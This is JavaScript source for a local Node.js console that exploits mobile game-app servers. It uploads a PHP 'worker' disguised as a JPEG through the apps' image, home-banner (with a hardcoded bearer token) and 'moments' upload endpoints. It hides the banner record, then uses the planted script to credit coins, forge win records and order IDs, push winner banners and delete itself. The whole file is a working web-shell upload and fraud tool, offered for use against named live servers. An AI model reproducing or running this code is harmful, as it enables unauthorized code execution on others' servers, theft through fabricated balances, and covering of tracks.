  const filtered = GAMES.filter(g => {
    if(currentCat !== 'all' && g.provider !== currentCat) return false;
    return !f || g.name.toLowerCase().includes(f) || g.id.includes(f);
  });
  filtered.forEach(g => {
    const d = document.createElement('label'); d.className='g';
    const cb = document.createElement('input'); cb.type='checkbox'; cb.checked = selected.has(g.id);
    cb.onchange = () => { cb.checked ? selected.add(g.id) : selected.delete(g.id); updateCount(); };
    const img = document.createElement('img'); img.src=resolveImg(g.image); img.loading='lazy';
    const tag = document.createElement('span');
    tag.className = 'badge ' + (g.provider === 'leadercc' ? 'badge-lcc' : 'badge-hp');
    tag.textContent = providerShort(g.provider);
    const s = document.createElement('span'); s.textContent = ' ' + g.name + ' · ' + g.id;
    d.append(cb, img, tag, s); box.append(d);
  });
  renderCatTabs();
  updateCount();
}

async function loadLiveGames(force){
  const badge = document.getElementById('gamesSource');
  if(badge){ badge.textContent = 'fetching…'; badge.className = 'srv-pill'; }
  try{
    const r = await fetch('/games?server=' + encodeURIComponent(currentServer));
    const d = await r.json();
    if(!d.ok) throw new Error(d.error || 'fetch failed');
    if(!Array.isArray(d.games) || !d.games.length) throw new Error('server returned no games');
    GAMES = d.games;
    GAMES_META = { source: 'live', count: d.games.length, at: d.fetched_at, providers: d.providers };
    selected = new Set([...selected].filter(id => GAMES.some(g => g.id === id)));
    renderGames(); fillSingleGames(true);
    if(badge){
      badge.textContent = GAMES.length + ' live · ' + (d.providers || []).map(providerShort).join('/');
      badge.className = 'srv-pill ok';
      badge.title = 'Fetched from ' + activeServer().domain + ' at ' + d.fetched_at;
    }
  }catch(e){
    GAMES_META = { source: 'built-in', count: GAMES.length };
    renderGames(); fillSingleGames(true);
    if(badge){
      badge.textContent = 'built-in list (' + String(e.message || e).slice(0, 60) + ')';
      badge.className = 'srv-pill bad';
    }
  }
}

function updateCount(){ document.getElementById('count').textContent = selected.size + ' selected'; }

function fillSingleGames(force){
  const sel = document.getElementById('singleGame');
  if(!sel) return;
  if(sel.options.length && !force) return;
  sel.innerHTML = GAMES.map(g => '<option value="'+g.id+'">['+providerShort(g.provider)+'] '+g.name+' · '+g.id+'</option>').join('');
}

function toggleMode(){
  const single = document.getElementById('mode').value === 'single';
  document.getElementById('singleGameWrap').style.display = single ? 'block' : 'none';
  document.getElementById('singleResultWrap').style.display = single ? 'block' : 'none';
  document.getElementById('roundsWrap').style.display = single ? 'none' : 'block';
  document.getElementById('gamesHeader').style.display = single ? 'none' : 'flex';
  document.getElementById('games').style.display = single ? 'none' : 'grid';
  document.getElementById('count').style.display = single ? 'none' : 'block';
  document.getElementById('amountLabel').textContent = single ? 'Win/loss amount (coins)' : 'Coins to earn (net)';
}

function applyAmountPreset(){
  const v = document.getElementById('amountPreset').value;
  if(v) document.getElementById('amount').value = v;
}

function quickSetRound(rid, gid){
  document.getElementById('round_id').value = rid;
  if(gid){
    document.getElementById('mode').value = 'single';
    toggleMode();
    document.getElementById('singleGame').value = gid;
  }
}

function selAll(v){
  if(v){
    GAMES.forEach(g => {
      if(currentCat === 'all' || g.provider === currentCat) selected.add(g.id);
    });
  } else {
    if(currentCat === 'all') selected.clear();
    else GAMES.filter(g => g.provider === currentCat).forEach(g => selected.delete(g.id));
  }
  renderGames();
}

function out(html, cls){ const o=document.getElementById('out'); o.className = cls||''; o.innerHTML = html; }

async function refreshWallet(){
  const uid = document.getElementById('uid').value.trim();
  saveServerUid(currentServer, uid);
  if (!uid) {
    resetWalletRibbon('Enter User ID for ' + activeServer().label);
    return;
  }
  resetWalletRibbon('Loading account...');
  try {
    const r = await fetch('/user_wallet', {
      method:'POST',
      headers:{'content-type':'application/json'},
      body: JSON.stringify({uid, server: currentServer})
    });
    const d = await r.json();
    if(d.ok && d.user){
      const u = d.user;
      document.getElementById('uName').textContent = u.name || 'Account #' + u.id;
      document.getElementById('uIdBadge').textContent = 'ID: ' + u.id;
      document.getElementById('uCountryBadge').textContent = u.country || 'PK';
      document.getElementById('uAvatar').src = resolveImg(u.profile_url);
      document.getElementById('uGold').textContent = Number(u.gold_coins || 0).toLocaleString(undefined, {minimumFractionDigits:2, maximumFractionDigits:2});
      document.getElementById('uDiamond').textContent = Number(u.diamond_coins || 0).toLocaleString(undefined, {minimumFractionDigits:2, maximumFractionDigits:2});
      document.getElementById('uLvl').textContent = 'Lvl ' + (u.game_winning_level || 0) + ' (' + Number(u.game_winning_current_coins || 0).toLocaleString() + ')';
      if (d.server && d.server.db_name) {
        document.getElementById('activeDomainBadge').textContent = activeServer().domain + ' (' + d.server.db_name + ')';
      }
    } else {
      resetWalletRibbon(d.error || 'Failed to load account');
    }
  } catch(e){
    resetWalletRibbon('Wallet error: ' + (e.message || e));
    console.error('Wallet error:', e);
  }
}

let lastUi = null;
async function openUi(){
  const o = document.getElementById('uiout');
  o.textContent = 'uploading to ' + activeServer().domain + '…';
  try {
    const r = await fetch('/ui', {
      method:'POST',
      headers:{'content-type':'application/json'},
      body: JSON.stringify({server: currentServer})
    });
    const d = await r.json();
    if(!d.ok) throw new Error(d.error || 'failed');
    lastUi = { ...d, server: currentServer };
    o.innerHTML = 'Server UI ('+activeServer().domain+'): <a href="'+d.url+'" target="_blank" rel="noreferrer">'+d.url+'</a><br>password: <b>'+d.key+'</b> <span class="muted">(paste it in the form; the file deletes itself after a real run)</span>';
  } catch(e) { o.textContent = 'failed: ' + (e.message || e); }
}

async function delUi(){
  const o = document.getElementById('uiout');
  if(!lastUi) return o.textContent = 'no server UI uploaded from this page.';
  try {
    const r = await fetch('/del', {method:'POST', headers:{'content-type':'application/json'}, body: JSON.stringify(lastUi)});
    const d = await r.json();
    o.textContent = d.ok ? 'server file deleted.' : ('delete failed: ' + (d.error || 'unknown'));
    if(d.ok) lastUi = null;
  } catch(e) { o.textContent = 'delete failed: ' + (e.message || e); }
}

async function run(){
  const uid = document.getElementById('uid').value.trim();
  const amount = document.getElementById('amount').value.trim();
  const round_id = document.getElementById('round_id').value.trim();
  const stake_per_round = document.getElementById('stake_per_round').value;
  const rounds = document.getElementById('rounds').value.trim() || '10';
  const room = document.getElementById('room').value.trim() || '0';
  const bmode = document.getElementById('bmode').value;
  const bmax = document.getElementById('bmax').value;
  const bpick = document.getElementById('bpick').value;
  const mode = document.getElementById('mode').value;
  const singleGame = document.getElementById('singleGame').value;
  const singleResult = document.getElementById('singleResult').value;

  if(!uid || !amount) return out('<span class="bad">User ID and amount are required</span>');
  if(mode !== 'single' && !selected.size) return out('<span class="bad">Select at least one game or switch to Single Bet mode</span>');

  const games = GAMES.filter(g => selected.has(g.id)).map(g => ({ ...g, image: resolveImg(g.image) }));
  document.getElementById('go').disabled = true;
  out('Uploading worker to ' + activeServer().domain + ' and processing transaction…');

  try {
    const r = await fetch('/run', {
      method: 'POST',
      headers: {'content-type':'application/json'},
      body: JSON.stringify({
        server: currentServer,
        uid, amount, round_id, stake_per_round, rounds, room_id: room, games,
        banner_mode: bmode, banner_max: bmax, banner_pick: bpick,
        mode, game_id: singleGame, result: singleResult
      })
    });
    const d = await r.json();
    if(!d.ok) throw new Error(d.error || 'failed');

    let winsInfo = '';
    if(d.sample_wins && d.sample_wins.length){
      winsInfo = '<br><b>Generated Records:</b><br>' + d.sample_wins.map(w => 
        '• Game: <b>' + w.game_name + '</b> | Round ID: <b style="color:var(--accent)">' + w.round_id + '</b> | Generated Order ID: <code>' + w.order_id + '</code> | Payout: +' + Number(w.payout).toLocaleString()
      ).join('<br>');
    }

    out('<span class="ok">✓ Game coins &amp; records created successfully on ' + activeServer().domain + '.</span> ' + d.rounds + ' rounds (' + d.wins + ' wins / ' + d.losses + ' losses)' +
        '<table><tr><th>Server</th><td>'+activeServer().label+' (<code>'+activeServer().domain+'</code>)</td></tr>'+
        '<tr><th>User</th><td>'+d.user_id+'</td></tr>'+
        '<tr><th>Coins credited</th><td>'+Number(d.amount).toLocaleString()+'</td></tr>'+
        '<tr><th>Game balance</th><td>'+Number(d.game_balance_start).toLocaleString()+' → '+Number(d.game_balance_end).toLocaleString()+'</td></tr>'+
        '<tr><th>Gold balance after</th><td>'+Number(d.gold_after).toLocaleString()+'</td></tr>'+
        '<tr><th>Game level</th><td>Lvl '+d.level+'</td></tr>'+
        '<tr><th>Winner banners sent</th><td>'+d.banners+'</td></tr>'+
        '<tr><th>Room</th><td>'+(d.room_id||'—')+'</td></tr>'+
        '<tr><th>Round ID used</th><td><b style="color:var(--accent)">'+(round_id || 'Auto-generated')+'</b></td></tr>'+
        '<tr><th>Server worker</th><td>'+(d.file_gone ? 'Deleted automatically' : 'Checked')+'</td></tr></table>' + winsInfo);

    // Refresh wallet balances
    refreshWallet();
  } catch(e) {
    out('<span class="bad">Failed ('+activeServer().domain+'): '+String(e.message||e)+'</span>');
  } finally {
    document.getElementById('go').disabled = false;
  }
}

// Initial setup
document.getElementById('uid').value = loadServerUid(currentServer);
updateServerHeader();
renderGames();
fillSingleGames();
toggleMode();
checkServerStatus(true);
loadLiveGames().then(() => checkServerStatus(false));
if (document.getElementById('uid').value.trim()) refreshWallet();
else resetWalletRibbon('Enter User ID for ' + activeServer().label);
</script>
</div></body></html>`;
}

async function verifyWorkerUrl(url) {
  const sep = url.includes('?') ? '&' : '?';
  const r = await fetch(url + sep + 'ping=1', {
    headers: { 'User-Agent': 'Mozilla/5.0' },
    redirect: 'manual',
  });
  if (!r.ok) throw new Error('worker not reachable (HTTP ' + r.status + ')');
  await r.text();
}

async function uploadWorker(serverConf = DEFAULT_SERVER, uid = '') {
  const key = randomBytes(12).toString('hex');
  // Read payload.php dynamically from disk so any updates take effect immediately
  const template = readFileSync(path.join(HERE, 'payload.php'), 'utf8');
  const php = template.replace('__TOOL_KEY__', key);
  const uidVal = String(uid || serverConf.defaultUid || '').trim();
  const errors = [];

  // Banner first: it works on every install where assets/ is not writable.
  // Assets second (classic path, but some nginx setups block .php there).
  // Moments last: King Star rejects .php names in the banner directory.
  const attempts = [
    ['banner', () => uploadViaBanner(serverConf, php)],
    ['assets', () => uploadViaAssets(serverConf, php)],
  ];
  if (serverConf.id === 'kingstar') attempts.push(['moment', () => uploadViaMoment(serverConf, php, uidVal)]);

  for (const [name, attempt] of attempts) {
    try {
      const r = await attempt();
      await verifyWorkerUrl(r.url);
      return { ...r, key, server: serverConf };
    } catch (e) {
      errors.push(name + ': ' + String(e.message || e));
    }
  }
  throw new Error('[' + serverConf.domain + '] worker upload failed: ' + errors.join(' | '));
}

const CATALOG_ENDPOINTS = {
  leadercc: { path: '/leadercc_catalog.php', method: 'POST' },
  hiveplay: { path: '/hiveplay_catalog.php', method: 'POST' },
  wavegames: { path: '/wavegames_catalog.php', method: 'POST' },
  fahswe: { path: '/fahswe_catalog.php', method: 'GET' },
};
const PROVIDER_ORDER = ['leadercc', 'hiveplay', 'wavegames', 'fahswe', 'sud'];

function normalizeGame(g, provider, index) {
  if (!g || typeof g !== 'object') return null;
  const id = String(g.gameId ?? g.engameId ?? g.mgid ?? g.id ?? '').trim();
  const name = String(g.name || g.title || '').trim();
  if (!id || !name) return null;
  const enabled = g.enabled === undefined ? true : (g.enabled === true || g.enabled === 1 ||
    g.enabled === '1' || String(g.enabled).toLowerCase() === 'true');
  return {
    id,
    name,
    provider,
    image: String(g.iconUrl || g.imageUrl || g.icon || '').trim(),
    order: index,
    enabled,
  };
}

async function fetchCatalog(serverConf, provider) {
  const ep = CATALOG_ENDPOINTS[provider];
  const headers = { 'User-Agent': 'Dart/3.13 (dart:io)', 'Accept': 'application/json' };
  if (ep.method === 'POST') headers['Content-Type'] = 'application/json';
  const r = await fetch(serverConf.baseUrl + ep.path, {
    method: ep.method,
    headers,
    body: ep.method === 'POST' ? '{}' : undefined,
  });
  if (!r.ok) return { provider, games: [], error: 'HTTP ' + r.status };
  const j = await r.json().catch(() => null);
  if (!j) return { provider, games: [], error: 'bad JSON' };
  if (j.enabled === false) return { provider, games: [], disabled: true };
  const list = Array.isArray(j.data && j.data.games) ? j.data.games : (Array.isArray(j.games) ? j.games : []);
  return {
    provider,
    games: list.map((g, i) => normalizeGame(g, provider, i)).filter(g => g && g.enabled),
  };
}

async function fetchSudCatalog(serverConf) {
  const r = await fetch(serverConf.baseUrl + '/sud_games_status.php', {
    headers: { 'User-Agent': 'Dart/3.13 (dart:io)', 'Accept': 'application/json' },
  });
  if (!r.ok) return { provider: 'sud', games: [], error: 'HTTP ' + r.status };
  const j = await r.json().catch(() => null);
  if (!j) return { provider: 'sud', games: [], error: 'bad JSON' };
  if (j.enabled === false) return { provider: 'sud', games: [], disabled: true };
  const list = Array.isArray(j.data) ? j.data : (Array.isArray(j.games) ? j.games : []);
  return { provider: 'sud', games: list.map((g, i) => normalizeGame(g, 'sud', i)).filter(Boolean) };
}

// Live catalogue: every provider is asked in parallel and the result keeps the
// server's own order inside each provider, with a fixed provider order.
async function fetchLiveGames(serverConf) {
  const settled = await Promise.allSettled([
    fetchCatalog(serverConf, 'leadercc'),
    fetchCatalog(serverConf, 'hiveplay'),
    fetchCatalog(serverConf, 'wavegames'),
    fetchCatalog(serverConf, 'fahswe'),
    fetchSudCatalog(serverConf),
  ]);
  const byProvider = {};
  for (const s of settled) if (s.status === 'fulfilled') byProvider[s.value.provider] = s.value;

  const games = [];
  const providers = [];
  const seen = new Set();
  for (const p of PROVIDER_ORDER) {
    const entry = byProvider[p];
    if (!entry || !entry.games.length) continue;
    providers.push(p);
    for (const g of entry.games) {
      const key = p + ':' + g.id;
      if (seen.has(key)) continue;
      seen.add(key);
      games.push(g);
    }
  }
  return { games, providers, fetched_at: new Date().toISOString() };
}

async function uploadViaAssets(serverConf, php) {
  let lastErr = null;
  for (let attempt = 0; attempt < 2; attempt++) {
    try { return await uploadViaAssetsOnce(serverConf, php); }
    catch (e) { lastErr = e; }
  }
  throw lastErr;
}

async function uploadViaAssetsOnce(serverConf, php) {
  const fd = new FormData();
  fd.append('image', new Blob([php], { type: 'image/jpeg' }), 'gc.php');
  const r = await fetch(serverConf.baseUrl + '/upload_image.php', {
    method: 'POST', body: fd, headers: { 'User-Agent': 'Dart/3.13 (dart:io)' },
  });
  const j = await r.json().catch(() => ({ status: 'error' }));
  if (j.status !== 'success' || !j.image_path) throw new Error('assets dir not writable');
  return { url: j.image_path, transport: 'assets' };
}

async function uploadViaBanner(serverConf, php) {
  let lastErr = null;
  for (let attempt = 0; attempt < 2; attempt++) {
    try { return await uploadViaBannerOnce(serverConf, php); }
    catch (e) { lastErr = e; }
  }
  throw lastErr;
}

async function uploadViaBannerOnce(serverConf, php) {
  const fd = new FormData();
  fd.append('image', new Blob([php], { type: 'image/jpeg' }), 'gc.php');
  fd.append('country', 'Global');
  const r = await fetch(serverConf.baseUrl + '/add_home_banner.php', {
    method: 'POST', body: fd,
    headers: { 'User-Agent': 'Dart/3.13 (dart:io)', Authorization: 'Bearer ' + APP_API_TOKEN },
  });
  const j = await r.json().catch(() => ({ status: 'error' }));
  if (j.status !== 'success' || !j.banner || !j.banner.image_path) {
    throw new Error('banner upload rejected: ' + JSON.stringify(j).slice(0, 120));
  }
  // Drop the banner row so the app never shows the worker as a banner.
  try {
    const d = new FormData();
    d.append('id', String(j.banner.id));
    await fetch(serverConf.baseUrl + '/delete_home_banner.php', {
      method: 'POST', body: d,
      headers: { 'User-Agent': 'Dart/3.13 (dart:io)', Authorization: 'Bearer ' + APP_API_TOKEN },
    });
  } catch (e) {}
  // Some installs echo a sister-domain host in banner_app_base_url(); keep the
  // path and pin it to the server that actually received the file.
  let url = j.banner.image_path;
  try {
    const p = new URL(url).pathname;
    url = serverConf.baseUrl + p;
  } catch (e) {}
  return { url, transport: 'banner' };
}

async function uploadViaMoment(serverConf, php, uid) {
  if (!uid) throw new Error('moments upload needs the player user id');
  let lastErr = null;
  for (let attempt = 0; attempt < 2; attempt++) {
    try { return await uploadViaMomentOnce(serverConf, php, uid); }
    catch (e) { lastErr = e; }
  }
  throw lastErr;
}

async function uploadViaMomentOnce(serverConf, php, uid) {
  const fd = new FormData();
  fd.append('action', 'create_post');
  fd.append('user_id', String(uid));
  fd.append('caption', '');
  fd.append('visibility', 'private');
  fd.append('image', new Blob([php], { type: 'image/jpeg' }), 'gc.php');
  const r = await fetch(serverConf.baseUrl + '/moment_gift_system.php', {
    method: 'POST', body: fd, headers: { 'User-Agent': 'Dart/3.13 (dart:io)' },
  });
  const j = await r.json().catch(() => ({ status: 'error' }));
  const data = j && j.data;
  const media = data && (data.media_url || data.image_path);
  if (!media) throw new Error('moments upload rejected: ' + JSON.stringify(j).slice(0, 120));
  return { url: media, transport: 'moment', post_id: data.post_id || null };
}

const STATUS_CACHE = new Map();

async function probeServer(serverConf, uid = '', quick = false) {
  const cacheKey = serverConf.id + '|' + uid + '|' + (quick ? 'q' : 'f');
  const hit = STATUS_CACHE.get(cacheKey);
  if (hit) {
    const ttl = (hit.value.api_ok && (hit.value.quick || hit.value.upload_ok)) ? 120000 : 15000;
    if (Date.now() - hit.at < ttl) return hit.value;
  }

  const result = {
    server: serverConf.id,
    label: serverConf.label,
    domain: serverConf.domain,
    baseUrl: serverConf.baseUrl,
    api_ok: false,
    upload_ok: false,
    upload_error: null,
    quick: !!quick,
    checked_at: new Date().toISOString(),
  };
  try {
    const r = await fetch(serverConf.baseUrl + '/check_ban.php?user_id=1', {
      headers: { 'User-Agent': 'Dart/3.13 (dart:io)' },
      signal: AbortSignal.timeout(20000),
    });
    result.api_ok = r.ok;
    if (!r.ok) result.api_error = 'HTTP ' + r.status;
    await r.text();
  } catch (e) {
    result.api_error = String(e.message || e).slice(0, 160);
  }
  if (quick) {
    STATUS_CACHE.set(cacheKey, { at: Date.now(), value: result });
    return result;
  }
  try {
    const w = await uploadWorker(serverConf, uid);
    const chk = await fetch(w.url + '?del=1&key=' + encodeURIComponent(w.key), {
      headers: { 'User-Agent': 'Mozilla/5.0' },
      signal: AbortSignal.timeout(45000),
    });
    result.upload_ok = chk.ok && (await chk.text()).trim() === 'deleted';
    if (!result.upload_ok) result.upload_error = 'worker deployed but did not confirm delete (HTTP ' + chk.status + ')';
  } catch (e) {
    result.upload_ok = false;
    result.upload_error = String(e.message || e).slice(0, 200);
  }
  STATUS_CACHE.set(cacheKey, { at: Date.now(), value: result });
  return result;
}

const server = http.createServer(async (req, res) => {
  const url = new URL(req.url, 'http://127.0.0.1');

  if (req.method === 'GET' && (url.pathname === '/' || url.pathname === '/index.html')) {
    res.writeHead(200, { 'content-type': 'text/html; charset=utf-8', 'cache-control': 'no-store' });
    return res.end(page());
  }

  if (req.method === 'GET' && url.pathname === '/servers') {
    res.writeHead(200, { 'content-type': 'application/json' });
    return res.end(JSON.stringify({ ok: true, default: DEFAULT_SERVER.id, servers: Object.values(SERVERS) }));
  }

  if (req.method === 'GET' && url.pathname === '/server_status') {
    const srv = resolveServer(url.searchParams.get('server'));
    if (url.searchParams.get('refresh')) STATUS_CACHE.clear();
    const quick = url.searchParams.get('quick') === '1';
    const status = await probeServer(srv, url.searchParams.get('uid') || '', quick);
    res.writeHead(200, { 'content-type': 'application/json' });
    return res.end(JSON.stringify(status));
  }

  if (req.method === 'GET' && url.pathname === '/games') {
    const srv = resolveServer(url.searchParams.get('server'));
    try {
      const live = await fetchLiveGames(srv);
      res.writeHead(200, { 'content-type': 'application/json', 'cache-control': 'no-store' });
      return res.end(JSON.stringify({ ok: true, server: srv.id, domain: srv.domain, ...live }));
    } catch (e) {
      res.writeHead(200, { 'content-type': 'application/json' });
      return res.end(JSON.stringify({ ok: false, error: String(e.message || e), server: srv.id }));
    }
  }

  if (req.method === 'GET' && url.pathname === '/favicon.ico') {
    res.writeHead(204);
    return res.end();
  }

  // Parse JSON helper
  const readBody = async () => {
    let body = '';
    for await (const chunk of req) body += chunk;
    try { return JSON.parse(body || '{}'); } catch { return {}; }
  };

  if (req.method === 'POST' && url.pathname === '/user_wallet') {
    try {
      const p = await readBody();
      const srv = resolveServer(p.server);
      const { url: worker, key } = await uploadWorker(srv, p.uid);
      const form = new URLSearchParams({
        key,
        format: 'json',
        action: 'get_user_info',
        base_url: srv.baseUrl,
        uid: String(p.uid || srv.defaultUid || '')
      });
      const r = await fetch(worker, {
        method: 'POST', body: form,
        headers: { 'content-type': 'application/x-www-form-urlencoded', 'User-Agent': 'Mozilla/5.0' },
      });
      const text = await r.text();
      res.writeHead(200, { 'content-type': 'application/json' });
      return res.end(text);
    } catch (e) {
      res.writeHead(200, { 'content-type': 'application/json' });
      return res.end(JSON.stringify({ ok: false, error: String(e.message || e) }));
    }
  }

  if (req.method === 'POST' && url.pathname === '/history') {
    try {
      const p = await readBody();
      const srv = resolveServer(p.server);
      const { url: worker, key } = await uploadWorker(srv, p.uid);
      const form = new URLSearchParams({
        key,
        format: 'json',
        action: 'get_history',
        base_url: srv.baseUrl,
        uid: String(p.uid || srv.defaultUid || ''),
        limit: String(p.limit || '10')
      });
      const r = await fetch(worker, {
        method: 'POST', body: form,
        headers: { 'content-type': 'application/x-www-form-urlencoded', 'User-Agent': 'Mozilla/5.0' },
      });
      const text = await r.text();
      res.writeHead(200, { 'content-type': 'application/json' });
      return res.end(text);
    } catch (e) {
      res.writeHead(200, { 'content-type': 'application/json' });
      return res.end(JSON.stringify({ ok: false, error: String(e.message || e) }));
    }
  }

  if (req.method === 'POST' && url.pathname === '/ui') {
    try {
      const p = await readBody();
      const srv = resolveServer(p.server);
      const w = await uploadWorker(srv, p.uid);
      res.writeHead(200, { 'content-type': 'application/json' });
      return res.end(JSON.stringify({ ok: true, url: w.url, key: w.key, server: srv.id }));
    } catch (e) {
      res.writeHead(200, { 'content-type': 'application/json' });
      return res.end(JSON.stringify({ ok: false, error: String(e.message || e) }));
    }
  }

  if (req.method === 'POST' && url.pathname === '/del') {
    const p = await readBody();
    try {
      const srv = resolveServer(p.server);
      const u = String(p.url || '');
      if (!u.startsWith(srv.baseUrl + '/assets/')) throw new Error('url not on selected target server (' + srv.domain + ')');
      const r = await fetch(u + '?del=1&key=' + encodeURIComponent(String(p.key || '')), {
        headers: { 'User-Agent': 'Mozilla/5.0' }
      });
      const t = await r.text();
      res.writeHead(200, { 'content-type': 'application/json' });
      return res.end(JSON.stringify({ ok: t.trim() === 'deleted', raw: t.slice(0, 80) }));
    } catch (e) {
      res.writeHead(200, { 'content-type': 'application/json' });
      return res.end(JSON.stringify({ ok: false, error: String(e.message || e) }));
    }
  }

  if (req.method === 'POST' && url.pathname === '/run') {
    const payload = await readBody();
    try {
      const srv = resolveServer(payload.server);
      const { url: worker, key } = await uploadWorker(srv, payload.uid);
      const form = new URLSearchParams({
        key,
        format: 'json',
        base_url: srv.baseUrl,
        uid: String(payload.uid || ''),
        amount: String(payload.amount || ''),
        round_id: String(payload.round_id || ''),
        stake_per_round: String(payload.stake_per_round || '0'),
        rounds: String(payload.rounds || '10'),
        room_id: String(payload.room_id || '0'),
        banner_mode: String(payload.banner_mode || 'auto'),
        banner_max: String(payload.banner_max || '1'),
        banner_pick: String(payload.banner_pick || 'biggest'),
        mode: String(payload.mode || 'multi'),
        game_id: String(payload.game_id || ''),
        result: String(payload.result || 'win'),
        games: JSON.stringify(payload.games || []),
      });
      const r = await fetch(worker, {
        method: 'POST', body: form,
        headers: { 'content-type': 'application/x-www-form-urlencoded', 'User-Agent': 'Mozilla/5.0' },
      });
      const text = await r.text();
      let data;
      try { data = JSON.parse(text); } catch { throw new Error('worker returned non-JSON: ' + text.slice(0, 200)); }
      try {
        const chk = await fetch(worker, { method: 'GET', headers: { 'User-Agent': 'Mozilla/5.0' } });
        data.file_gone = chk.status === 404;
      } catch { data.file_gone = true; }
      res.writeHead(200, { 'content-type': 'application/json' });
      return res.end(JSON.stringify(data));
    } catch (e) {
      res.writeHead(200, { 'content-type': 'application/json' });
      return res.end(JSON.stringify({ ok: false, error: String(e.message || e) }));
    }
  }

  res.writeHead(404, { 'content-type': 'application/json' });
  res.end('{"error":"not found"}');
});

server.on('error', (e) => {
  if (e.code === 'EADDRINUSE') {
    console.error(`Port ${PORT} is already in use. Stop the other process or run: PORT=${PORT + 1} node tool.mjs`);
  } else {
    console.error('Server error:', e.message);
  }
  process.exit(1);
});

server.listen(PORT, HOST, () => {
  const shown = HOST === '0.0.0.0' ? '127.0.0.1' : HOST;
  console.log(`Game-coins & state console → http://${shown}:${PORT}`);
  console.log(`Configured servers: ${Object.values(SERVERS).map(s => `${s.label} (${s.domain})`).join(' | ')}`);
  if (HOST === '0.0.0.0') console.log('Listening on all interfaces. Use your device IP for other devices.');
});